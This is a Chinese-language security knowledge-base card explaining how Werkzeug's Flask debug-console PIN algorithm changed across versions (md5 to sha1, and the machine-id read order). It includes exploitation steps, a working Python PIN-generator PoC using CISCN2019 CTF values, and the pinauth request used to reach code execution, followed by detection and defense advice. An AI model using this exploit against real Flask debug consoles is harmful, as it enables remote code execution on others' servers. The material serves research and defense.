---
id: web-python-framework-werkzeug-debug-pin-version-matrix-md5-sha1
title: Werkzeug 调试 PIN 版本差异：md5/sha1 算法与 machine-id 读取顺序不同，按版本构造才能算出 Flask 调试控制台 PIN
type: scenario
domain: web
path: web/python/framework
technique: werkzeug-debug-pin-version-matrix
aliases:
- Flask PIN 版本差异
- Werkzeug PIN md5 sha1
- Python2 Flask PIN
- machine-id 读取顺序
- Docker Flask PIN
tags:
- flask
- werkzeug
- debug-mode
- pin
- md5
- sha1
- machine-id
- docker
- python2
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V808
  verified_at: '2026-11-15T09:45:47+08:00'
  notes: 已对照原文全文核对（本文无本地图片，外链 GitHub/本机路径未下载，环境无网络无法补读）：六参数、md5/sha1 分代（2.0.0 起 sha1）、machine-id 三阶段读取顺序与 partition/rpartition 正则、CISCN2019 web4 的 glzjin/py2.7 pyc/boot_id/92a02e1e8d52 参数均与原文一致；版本矩阵与既有主卡（现代 sha1+认证流程）区分明确。dedup 仅 related；dup-scan 无涉及 pair；原文讨论历史版本行为，未设 affected_versions。原文内部对 0.16.0 边界表述略有出入，卡内按原文最终总结采用。
---

## 一句话结论

Flask/Werkzeug 调试控制台的 PIN 都由同样的六个 bits 派生，但 Werkzeug 在 2.0.0（2021-05-11）起把摘要从 md5 改成 sha1，且 machine-id 的读取来源与顺序在 0.15.5、0.16.0 两次更新中改过；按目标实际版本选对算法与读取顺序（尤其是 Python2/旧版镜像的 md5 与容器 cgroup 正则）才能算出正确 PIN，否则六个参数都对也会认证失败。

## 原理

- **六个参数不变**：
  ```python
  probably_public_bits = [username, modname, app.__name__, mod.__file__]
  private_bits = [str(uuid.getnode()), get_machine_id()]
  ```
  前四项分别来自运行用户、`flask.app`、`Flask`、`flask/app.py` 的绝对路径（Python2 为 `.pyc`，Python3 为 `.py`）；`uuid.getnode()` 是 MAC 整型；`get_machine_id()` 按平台/版本读取不同文件。
- **摘要算法分代**：
  - Werkzeug 2.0.0 之前：`hashlib.md5()` 依次 update 各 bit，再 update `b'cookiesalt'`、`b'pinsalt'`，取 `%09d` 前 9 位分组。
  - Werkzeug 2.0.0（2021-05-11）之后：改为 `hashlib.sha1()`，其余后处理相同（先用 `cookiesalt`，再 `pinsalt`，取前 9 位按 5/4/3 分组）。
  - Python2 环境绝大多数是 md5，Python3 旧库也可能仍是 md5；用错算法得到的 PIN 必然错误。
- **machine-id 读取顺序分代**：
  - 0.15.5（2019-07-17）之前：`/etc/machine-id` → `/proc/sys/kernel/random/boot_id` → macOS `ioreg` 序列号 → Windows `MachineGuid`。
  - 0.15.5 - 0.16.0：新增 Docker 优先，`/proc/self/cgroup` 第一行用 `value.strip().partition("/docker/")[2]` 取容器 ID；之后才是 `/etc/machine-id` 等。
  - 0.16.0（2019-09-19）之后：容器顺序下移，先 `/etc/machine-id`、`/proc/sys/kernel/random/boot_id`，再 `/proc/self/cgroup`，正则改为 `f.readline().strip().rpartition(b"/")[2]`。
  - 若目标文件不存在会继续落到下一来源；容器里 `/etc/machine-id` 常缺失，最终可能用 `boot_id`（每次开机变化）或 cgroup 容器 ID。
- **为什么必须按版本**：PIN 是把 bits 做哈希后取前 9 位，任何一项不同（算法、机器 ID 来源、路径 `.pyc`/`.py`、用户名）都会得到完全不同的 9 位数字；版本判断错误时表现为“参数看似都对但 PIN 始终不对”。
- **信息收集面**：`username` 可读 `/etc/passwd`；`mod.__file__` 可由报错/文件读取/requirements 推断；MAC 读 `/sys/class/net/eth0/address` 或同网段 ARP；machine-id 按版本顺序尝试 `/proc/self/cgroup`、`/etc/machine-id`、`/proc/sys/kernel/random/boot_id`；Werkzeug 版本可从报错页、`pip freeze`、源码或文件读取获得。

## 触发条件

- Flask 以 debug 模式运行，Werkzeug 调试控制台可从攻击者网络访问，且能触发未处理异常看到 PIN 输入页。
- 能通过文件读取/报错/同网段 ARP 等收集上述六个 bits。
- 能判断目标 Werkzeug 版本（或至少判断 Python2/3 与是否为 2.0.0 之前），以选择 md5/sha1 与 machine-id 顺序。
- 无 `WERKZEUG_DEBUG_PIN` 硬编码等额外保护。

## 利用步骤

1. 确认调试页与控制台，收集 `/etc/passwd` 等确定运行用户名。
2. 判断版本：Werkzeug 2.0.0 之前用 md5，之后用 sha1；Python2 多为 md5，Python3 需看库版本。
3. 按版本选 machine-id 来源：先看目标是否有 `/proc/self/cgroup`（Docker）、`/etc/machine-id`、`/proc/sys/kernel/random/boot_id`；旧版容器用 `partition("/docker/")`，0.16.0 后用 `rpartition(b"/")`。
4. 收集 MAC（`/sys/class/net/eth0/address` 或 `arp -a`）、模块路径（Python2 `.pyc`）、用户名、模块名/应用名（默认 `flask.app`/`Flask`）。
5. 用对应版本的算法脚本计算 PIN（md5 或 sha1）。
6. 触发未处理异常取得 `SECRET`/`frame-<n>`，通过 `__debugger__=yes&cmd=pinauth&s=...&pin=...` 认证后执行 Python 代码。

## PoC

旧版（md5）PIN 计算，与 Werkzeug 2.0.0 之前一致；新版把 `hashlib.md5()` 换成 `hashlib.sha1()` 即可：

```python
import hashlib
from itertools import chain

def get_pin(public_bits, private_bits, algo="md5"):
    h = hashlib.new(algo)
    for bit in chain(public_bits, private_bits):
        if not bit:
            continue
        if isinstance(bit, str):
            bit = bit.encode("utf-8")
        h.update(bit)
    h.update(b"cookiesalt")
    h.update(b"pinsalt")
    num = ("%09d" % int(h.hexdigest(), 16))[:9]
    for size in (5, 4, 3):
        if len(num) % size == 0:
            return "-".join(num[i:i+size].rjust(size, "0") for i in range(0, len(num), size))
    return num

# CISCN2019 华东南 web4（Python2.7 + 旧 Werkzeug，Docker）
public_bits = ["glzjin", "flask.app", "Flask",
               "/usr/local/lib/python2.7/site-packages/flask/app.pyc"]
private_bits = [
    str(int("92a02e1e8d52", 16)),                  # /sys/class/net/eth0/address
    "0e5d30fa-26d7-42e1-a736-fc8a2e419c51",        # /proc/sys/kernel/random/boot_id
]
print(get_pin(public_bits, private_bits, algo="md5"))   # 旧版 PIN
print(get_pin(public_bits, private_bits, algo="sha1"))  # 2.0.0+ 环境才用
```

原文在本地环境（Werkzeug 0.16.0）与 CISCN2019 靶场均复现成功；本库未复跑。

## 变体与关联

- [[web-python-framework-flask-werkzeug-debug-pin-forgery]]：现代 sha1 算法与 `__debugger__` 认证执行的主流程卡；本卡补充版本分代与 md5/旧 machine-id 顺序，两卡配合使用。
- [[web-python-framework-flask-debug-pin-file-read-console-rce]]：通过任意文件读取拿到硬编码 `WERKZEUG_DEBUG_PIN` 的另一条路。
- **平台差异**：macOS 用 `ioreg -c IOPlatformExpertDevice -d 2` 的 serial-number；Windows 用注册表 `HKLM\SOFTWARE\Microsoft\Cryptography\MachineGuid`。
- **容器差异**：Docker 的 `/proc/self/cgroup` 正则随版本变化；镜像无 `/etc/machine-id` 时落到 `boot_id`（重启即变，需重新收集）。
- **边界**：版本未知且无法读取文件时，可分别用 md5/sha1、不同 machine-id 来源组合穷举，但组合数有限；生产关闭 debug 后整套失效。

## 检测与防御

- **检测**：与主卡一致——500 页面出现 Werkzeug traceback/Console Locked、请求含 `__debugger__=yes`/`cmd=pinauth`；额外关注短时间内对不同 PIN 的多次尝试（说明攻击者在按版本穷举算法/机器 ID）。
- **防御**：生产关闭 debug；固定并随机化 `WERKZEUG_DEBUG_PIN`；限制调试器绑定地址与访问来源；不向客户端泄露版本/路径/异常细节；升级 Werkzeug 不能消除 PIN 可推导性，只能改变算法，核心仍是关闭调试器。
- **审计**：容器镜像中避免内置固定 machine-id/可预测 MAC；对调试端口暴露做资产排查。
